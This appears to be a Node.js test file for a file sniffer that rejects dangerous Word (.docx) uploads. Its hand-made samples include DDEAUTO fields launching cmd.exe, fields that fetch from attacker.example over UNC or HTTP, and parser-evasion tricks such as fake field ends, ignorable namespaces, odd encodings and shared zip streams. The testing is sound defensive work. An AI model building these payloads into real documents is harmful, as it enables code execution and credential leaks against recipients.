// A .docx's fields read as Word reads them (src/forms/office.mjs fieldRisk): a field inside another field's instruction
// (its result becomes part of the instruction: "DDEAUTO" built from a QUOTE field's character codes), and fields that
// fetch from another address when the document is opened (INCLUDEPICTURE, INCLUDETEXT, INCLUDE, LINK, IMPORT), named by
// the first run of letters of the instruction in any case. Every sample is made here, by hand; time stays linear.
import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { sniffFile } from '../src/forms/files.mjs';
import { fieldName } from '../src/forms/office.mjs';
import { makeZip } from './forms-files-support.mjs';

const xml = Buffer.from('<?xml version="1.0"?><x/>');
const docx = (body) => makeZip({ '[Content_Types].xml': xml, 'word/document.xml': Buffer.from(`<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`) });
const mark = (kind) => `<w:r><w:fldChar w:fldCharType="${kind}"/></w:r>`;
const instr = (t) => `<w:r><w:instrText xml:space="preserve">${t}</w:instrText></w:r>`;
const text = (t) => `<w:r><w:t>${t}</w:t></w:r>`;
/** A complex field: begin, its instruction runs, separate, its result, end. */
const field = (code, result = '') => `${mark('begin')}${code}${mark('separate')}${result}${mark('end')}`;
const p = (...parts) => `<w:p>${parts.join('')}</w:p>`;
const refused = (body, pattern) => {
  const r = sniffFile(docx(body));
  assert.equal(r.type, null, `taken: ${body.slice(0, 120)}`);
  assert.match(r.why, pattern, body.slice(0, 120));
};
const taken = (body) => assert.deepEqual(sniffFile(docx(body)), { type: 'docx' }, body.slice(0, 120));

describe('a field inside another field’s instruction', () => {
  test('DDEAUTO built from a nested QUOTE field’s result (character codes): refused', () => {
    refused(p(field(`${instr(' ')}${field(instr('QUOTE 68 68 69 65 85 84 79'), text('DDEAUTO'))}${instr(' c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"')}`)), /field inside another field’s instruction/);
    // the nested field's instruction alone is harmless; it is where it sits that is refused
    refused(p(field(`${instr(' IF ')}${field(instr(' MERGEFIELD Name '), text('Jane'))}${instr(' = "Jane" "Hi" "Hello" ')}`)), /field inside another field’s instruction/);
  });

  test('a simple field inside a field’s instruction: refused', () => {
    refused(p(field(`${instr(' DD')}<w:fldSimple w:instr=" QUOTE 69 "><w:r><w:t>E</w:t></w:r></w:fldSimple>${instr('AUTO c:\\\\x.exe ')}`)), /field inside another field’s instruction/);
  });

  test('a field in another field’s result is fine: a table of contents with its page references, a hyperlink in a result', () => {
    taken(p(field(instr(' TOC \\o "1-3" \\h '), `${text('Intro ')}${field(instr(' PAGEREF _Toc1 \\h '), text('2'))}${field(instr(' HYPERLINK \\l "_Toc2" '), text('Next'))}`)));
  });
});

describe('fields that fetch from another address when the document is opened', () => {
  const cases = {
    'INCLUDEPICTURE from a share': ' INCLUDEPICTURE "\\\\\\\\attacker.example\\\\s\\\\a.png" \\d ',
    'INCLUDETEXT from the web': ' INCLUDETEXT "http://attacker.example/x.docx" ',
    'INCLUDE (Word’s older name)': ' INCLUDE "\\\\\\\\attacker.example\\\\s\\\\x.doc" ',
    LINK: ' LINK Excel.Sheet.8 "\\\\\\\\attacker.example\\\\s\\\\b.xls" "" \\a ',
    IMPORT: ' IMPORT "http://attacker.example/c.png" ',
    'no space before the address': 'INCLUDEPICTURE"http://attacker.example/d.png"',
    'a switch right after the name, lower case': 'includepicture\\d "http://attacker.example/e.png"',
    'mixed case': ' IncludeText "http://attacker.example/f" ',
    'a character reference': ' &#73;NCLUDEPICTURE "http://attacker.example/g.png" ',
  };
  test('in instrText runs: each refused, naming the field', () => {
    for (const [what, code] of Object.entries(cases)) refused(p(field(instr(code))), /field \(it fetches from another address/);
    // split across two runs
    refused(p(field(`${instr(' INCLUDE')}${instr('PICTURE "http://attacker.example/h.png" ')}`)), /INCLUDEPICTURE field/);
  });
  test('in a simple field: each refused', () => {
    for (const [what, code] of Object.entries(cases)) refused(p(`<w:fldSimple w:instr="${code.replaceAll('"', '&quot;')}"><w:r><w:t>x</w:t></w:r></w:fldSimple>`), /field \(it fetches from another address/);
  });
  test('ordinary fields are fine, whatever words follow their name', () => {
    for (const code of [' HYPERLINK "https://www.example.com/" \\o "Open this link" ', ' MERGEFIELD IncludePictureUrl ', ' PAGE ', ' REF Link_1 \\h ', ' DOCPROPERTY Import ']) taken(p(field(instr(code), text('x'))));
  });
  test('the name is the first run of letters', () => {
    assert.equal(fieldName(' INCLUDEPICTURE"http://x"'), 'INCLUDEPICTURE');
    assert.equal(fieldName('includepicture\\d "x"'), 'INCLUDEPICTURE');
    assert.equal(fieldName('  \\* x'), 'X');
    assert.equal(fieldName(''), '');
  });
});

test('time grows in step with the part: many fields, and fields opened inside fields', () => {
  const best = (f) => {
    let t = Infinity;
    for (let i = 0; i < 3; i++) {
      const s = performance.now();
      f();
      t = Math.min(t, performance.now() - s);
    }
    return t;
  };
  const many = (n) => docx(p(field(instr(' PAGE '), text('1')).repeat(n)));
  const [a, b] = [many(2000), many(8000)];
  const ta = Math.max(best(() => sniffFile(a)), 0.5);
  const tb = best(() => sniffFile(b));
  assert.ok(tb < ta * 10 || tb < 30, `4x the fields: ${tb.toFixed(1)} ms against ${ta.toFixed(1)} ms`);
  // results nested 20,000 deep (each field in the one before's result): no stack, no square
  const deep = docx(p(`${mark('begin')}${instr(' PAGE ')}${mark('separate')}`.repeat(20000), mark('end').repeat(20000)));
  assert.ok(best(() => sniffFile(deep)) < 1500);
});

describe('round 3: field marks written as references, a main part elsewhere, more fetching fields', () => {
  test('threat: a field mark written with a character reference (&#98;egin) is a begin, and an odd mark is refused', () => {
    const begin = (v) => `<w:r><w:fldChar w:fldCharType="${v}"/></w:r>`;
    const nestedDde = (b) => p(begin(b), instr(' DD'), field(instr(' QUOTE "EAUTO" '), text('EAUTO')), instr(' c:\\x\\cmd.exe "/c calc" '), mark('separate'), mark('end'));
    for (const b of ['&#98;egin', '&#x62;egin', ' begin', 'Begin', 'start']) assert.equal(sniffFile(docx(nestedDde(b))).type, null, b);
  });

  test('threat: deleted instruction text, RD and DATABASE count like the others', () => {
    const del = `<w:r><w:delInstrText xml:space="preserve"> INCLUDEPICTURE "\\\\x\\s\\a.png" </w:delInstrText></w:r>`;
    assert.equal(sniffFile(docx(p(mark('begin'), del, mark('separate'), mark('end')))).type, null, 'delInstrText');
    for (const code of [' RD "\\\\server\\x.docx" ', ' DATABASE \\d "c:\\x.mdb" ']) assert.equal(sniffFile(docx(p(field(instr(code))))).type, null, code);
  });

  test('threat: the main part is where Word looks for it: a .rels pointing elsewhere is refused, and Word parts in any folder are read', () => {
    const T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument';
    const rels = (target) => Buffer.from(`<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="${T}" Target="${target}"/></Relationships>`);
    const doc = (body) => Buffer.from(`<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`);
    const dde = p(field(instr(' DDEAUTO c:\\x\\cmd.exe "/c calc" ')));
    const elsewhere = makeZip({ '[Content_Types].xml': xml, '_rels/.rels': rels('/word/sub/main.xml'), 'word/document.xml': doc(p(text('DUMMY'))), 'word/sub/main.xml': doc(p(text('REAL'))) });
    assert.equal(sniffFile(elsewhere).type, null, 'main part elsewhere');
    const deeper = makeZip({ '[Content_Types].xml': xml, '_rels/.rels': rels('word/document.xml'), 'word/document.xml': doc(p(text('ok'))), 'word/parts/header9.xml': doc(dde) });
    assert.equal(sniffFile(deeper).type, null, 'a Word part in a subfolder is read');
    const fine = makeZip({ '[Content_Types].xml': xml, '_rels/.rels': rels('word/document.xml'), 'word/document.xml': doc(p(field(instr(' PAGE '), text('1')))) });
    assert.equal(sniffFile(fine).type, 'docx', 'the usual place');
  });
});

describe('round 4: inserted chunks, marks Word never sees, parts with any name', () => {
  const W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main';
  const MC = 'http://schemas.openxmlformats.org/markup-compatibility/2006';
  const REL = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
  const doc = (body, extra = '') => Buffer.from(`<?xml version="1.0"?><w:document xmlns:w="${W}" xmlns:mc="${MC}" xmlns:x="urn:x"${extra}><w:body>${body}</w:body></w:document>`);
  const rels = (list) => Buffer.from(`<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${list}</Relationships>`);
  const main = rels(`<Relationship Id="r1" Type="${REL}/officeDocument" Target="word/document.xml"/>`);

  test('threat: an altChunk (another document Word pours in when it opens) is refused', () => {
    const z = makeZip({ '[Content_Types].xml': xml, '_rels/.rels': main, 'word/document.xml': doc('<w:altChunk r:id="rId9"/>'), 'word/_rels/document.xml.rels': rels(`<Relationship Id="rId9" Type="${REL}/aFChunk" Target="chunk.rtf"/>`), 'word/chunk.rtf': Buffer.from('{\\rtf1{\\field{\\*\\fldinst DDEAUTO c:\\\\x\\\\cmd.exe "/k calc"}}}') });
    assert.equal(sniffFile(z).type, null);
  });

  test('threat: a field end Word never sees (in one branch of mc:AlternateContent, or under an ignorable prefix) is refused', () => {
    const fakeEnd = `<mc:AlternateContent><mc:Choice Requires="x"><w:r><w:fldChar w:fldCharType="end"/></w:r></mc:Choice><mc:Fallback/></mc:AlternateContent>`;
    const a = p(mark('begin'), instr(' DD'), fakeEnd, instr('EAUTO c:\\x\\cmd.exe '), mark('separate'), mark('end'));
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(a) })).type, null, 'a branch ends a field begun outside');
    const b = p(mark('begin'), instr(' DD'), '<w:r><x:fldChar x:fldCharType="end"/></w:r>', instr('EAUTO c:\\x\\cmd.exe '), mark('separate'), mark('end'));
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(b, ' mc:Ignorable="x"') })).type, null, 'a mark under another prefix');
    const c = p(mark('begin'), instr(' DD'), '<x:wrap><w:r><w:fldChar w:fldCharType="end"/></w:r></x:wrap>', instr('EAUTO cmd '), mark('separate'), mark('end'));
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(c, ' mc:Ignorable="x"') })).type, null, 'a Word mark inside an element Word ignores');
    const d = p(mark('begin'), instr(' DD'), `<mc:AlternateContent><mc:Choice Requires="x">${instr('QQ')}</mc:Choice><mc:Fallback/></mc:AlternateContent>`, instr('EAUTO cmd '), mark('separate'), mark('end'));
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(d) })).type, null, 'instruction text inside a branch');
    // a field wholly inside each branch is fine: a PAGE field in a text box, as Word writes it
    const box = (inner) => `<w:r><mc:AlternateContent><mc:Choice Requires="wps"><w:drawing><w:txbxContent>${inner}</w:txbxContent></w:drawing></mc:Choice><mc:Fallback><w:pict><w:txbxContent>${inner}</w:txbxContent></w:pict></mc:Fallback></mc:AlternateContent></w:r>`;
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(p(box(p(field(instr(' PAGE '), text('1')))))) })).type, 'docx', 'text box PAGE');
  });

  test('threat: a Word part with any name (header1.txt, no extension) is read; _RELS/.RELS is the same part; pictures are not read', () => {
    const dde = doc(p(field(instr(' DDEAUTO c:\\x\\cmd.exe "/c calc" '))));
    for (const name of ['word/header1.txt', 'word/header1', 'word/media/image1.png']) {
      assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, '_rels/.rels': main, 'word/document.xml': doc(p(text('ok'))), [name]: dde })).type, null, name);
    }
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, '_RELS/.RELS': rels(`<Relationship Id="r1" Type="${REL}/officeDocument" Target="word/main.txt"/>`), 'word/document.xml': doc(p(text('x'))), 'word/main.txt': dde })).type, null, '_RELS/.RELS');
    const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(5000, 7)]);
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, '_rels/.rels': main, 'word/document.xml': doc(p(text('ok'))), 'word/media/image1.png': png, 'word/fonts/font1.odttf': Buffer.alloc(3000, 0xa5) })).type, 'docx', 'a picture and a font');
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(p(text('a'))), 'word/Document.XML': dde })).type, null, 'two parts, one name');
  });
});

describe('round 5: namespaces scoped as Word reads them, encodings, shared bytes', () => {
  const W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main';
  const MC = 'http://schemas.openxmlformats.org/markup-compatibility/2006';
  const doc = (body, extra = '') => Buffer.from(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="${W}" xmlns:mc="${MC}" xmlns:x="urn:x"${extra}><w:body>${body}</w:body></w:document>`);
  const one = (body, extra) => sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(body, extra) }));
  const split = (middle) => p(mark('begin'), instr(' DD'), middle, instr('EAUTO c:\\x\\cmd.exe '), mark('separate'), mark('end'));

  test('threat: an ignorable namespace under a second prefix, or an ignorable attribute, cannot fake an end', () => {
    assert.equal(one(split('<y:wrap xmlns:y="urn:x"><w:r><w:fldChar w:fldCharType="end"/></w:r></y:wrap>'), ' mc:Ignorable="x"').type, null, 'second prefix');
    assert.equal(one(split('<w:r><w:fldChar x:fldCharType="end"/></w:r>'), ' mc:Ignorable="x"').type, null, 'ignorable attribute');
    assert.equal(one(split('<w:r><w:fldChar fldCharType="end"/></w:r>')).type, null, 'attribute with no namespace');
    assert.equal(one(p(`<w:fldSimple x:instr=" PAGE " w:instr=" DDEAUTO cmd "/>`), ' mc:Ignorable="x"').type, null, 'fldSimple instr in two namespaces');
  });

  test('threat: a stray child of mc:AlternateContent is sealed like its branches', () => {
    assert.equal(one(split(`<mc:AlternateContent><w:r><w:fldChar w:fldCharType="end"/></w:r><mc:Choice Requires="x"/><mc:Fallback/></mc:AlternateContent>`)).type, null);
  });

  test('a SharePoint metadata part that re-binds the default namespace on inner elements is a plain Word file', () => {
    const item = Buffer.from(`<?xml version="1.0" encoding="utf-8"?><p:properties xmlns:p="http://schemas.microsoft.com/office/2006/metadata/properties" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><documentManagement><TaxCatchAll xmlns="0d3e5f8a-1111-2222-3333-444455556666"/><lcf76f155ced4ddcb4097134ff3c332f xmlns="9a8b7c6d-aaaa-bbbb-cccc-ddddeeeeffff"><Terms xmlns="http://schemas.microsoft.com/office/infopath/2007/PartnerControls"></Terms></lcf76f155ced4ddcb4097134ff3c332f></documentManagement></p:properties>`);
    const z = makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(p(field(instr(' PAGE '), text('1')))), 'customXml/item4.xml': item });
    assert.equal(sniffFile(z).type, 'docx');
    // and a re-bound default namespace around a mark not in Word's namespace is still refused
    assert.equal(one(split('<a xmlns="urn:x"><fldChar fldCharType="end"/></a>')).type, null);
  });

  test('threat: a part in UTF-7, UTF-32 or with a NUL is refused; UTF-8 and UTF-16 are read', () => {
    const utf7 = Buffer.from(`<?xml version="1.0" encoding="UTF-7"?><w:document xmlns:w="${W}"><w:body>${p(field(instr(' +AEQ-DEAUTO cmd ')))}</w:body></w:document>`);
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': utf7 })).type, null, 'UTF-7');
    const body = `<w:document xmlns:w="${W}"><w:body>${p(field(instr(' DDEAUTO cmd ')))}</w:body></w:document>`;
    const le32 = Buffer.alloc(4 + body.length * 4);
    le32.writeUInt32LE(0xfeff, 0);
    for (let i = 0; i < body.length; i++) le32.writeUInt32LE(body.charCodeAt(i), 4 + i * 4);
    const be32 = Buffer.alloc(le32.length);
    for (let i = 0; i < le32.length; i += 4) be32.writeUInt32BE(le32.readUInt32LE(i), i);
    for (const [label, data] of [['UTF-32LE', le32], ['UTF-32BE', be32]]) {
      assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(p(text('ok'))), 'word/header1.bin': data })).type, null, label);
    }
    const utf16 = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(`<?xml version="1.0" encoding="UTF-16"?><w:document xmlns:w="${W}"><w:body>${p(text('ok'))}</w:body></w:document>`, 'utf16le')]);
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': utf16 })).type, 'docx', 'UTF-16');
  });

  test('threat: two entries sharing one stream of bytes are refused', () => {
    const z = makeZip({ '[Content_Types].xml': xml, 'word/document.xml': doc(p(text('ok'))), 'word/a.bin': Buffer.from('<x/>'), 'word/b.bin': Buffer.from('<y/>') });
    const sig = Buffer.from([0x50, 0x4b, 0x01, 0x02]);
    const at = [];
    for (let i = z.indexOf(sig); i >= 0; i = z.indexOf(sig, i + 1)) at.push(i);
    z.writeUInt32LE(z.readUInt32LE(at[2] + 42), at[3] + 42);
    assert.equal(sniffFile(z).type, null);
  });
});

describe('round 6: an instruction is plain text', () => {
  const W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main';
  const MC = 'http://schemas.openxmlformats.org/markup-compatibility/2006';
  const one = (inner) => sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': Buffer.from(`<?xml version="1.0"?><w:document xmlns:w="${W}" xmlns:mc="${MC}" xmlns:x="urn:x" mc:Ignorable="x"><w:body>${p(mark('begin'), `<w:r><w:instrText xml:space="preserve">${inner}</w:instrText></w:r>`, mark('separate'), mark('end'))}</w:body></w:document>`) }));

  test('threat: an element inside instrText (one Word removes, or an mc branch Word picks) is refused', () => {
    assert.equal(one('DD<x:j>Z</x:j>EAUTO c:\\x\\cmd.exe').type, null, 'ignorable element');
    assert.equal(one('DD<y:j xmlns:y="urn:x">Z</y:j>EAUTO c:\\x\\cmd.exe').type, null, 'alias prefix');
    assert.equal(one('INCLUDE<x:j>Q</x:j>PICTURE "http://example.com/a.png"').type, null, 'INCLUDEPICTURE');
    assert.equal(one('DD<mc:AlternateContent><mc:Choice Requires="w14">E</mc:Choice><mc:Fallback>X</mc:Fallback></mc:AlternateContent>AUTO cmd').type, null, 'AlternateContent');
    assert.equal(one(' PAGE ').type, 'docx', 'a plain instruction');
  });
});

describe('many pictures that pack well', () => {
  test('a Word file with 800 plain white pictures is a plain Word file, and 4,990 packed parts are still looked at fast', () => {
    const W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main';
    const doc = Buffer.from(`<?xml version="1.0"?><w:document xmlns:w="${W}"><w:body><w:p/></w:body></w:document>`);
    const bmp = Buffer.concat([Buffer.from('BM'), Buffer.alloc(300_000, 0xff)]);
    const parts = { '[Content_Types].xml': xml, 'word/document.xml': doc };
    for (let i = 0; i < 800; i++) parts[`word/media/image${i}.bmp`] = bmp;
    let t0 = Date.now();
    assert.equal(sniffFile(makeZip(parts)).type, 'docx');
    assert.ok(Date.now() - t0 < 3000, `800 pictures: ${Date.now() - t0} ms`);
    const bombs = { '[Content_Types].xml': xml, 'word/document.xml': doc };
    const bomb = Buffer.alloc(200_000, 0x20);
    for (let i = 0; i < 4990; i++) bombs[`word/x${i}`] = bomb;
    const z = makeZip(bombs);
    t0 = Date.now();
    sniffFile(z);
    assert.ok(Date.now() - t0 < 1500, `4,990 bombs: ${Date.now() - t0} ms`);
  });
});
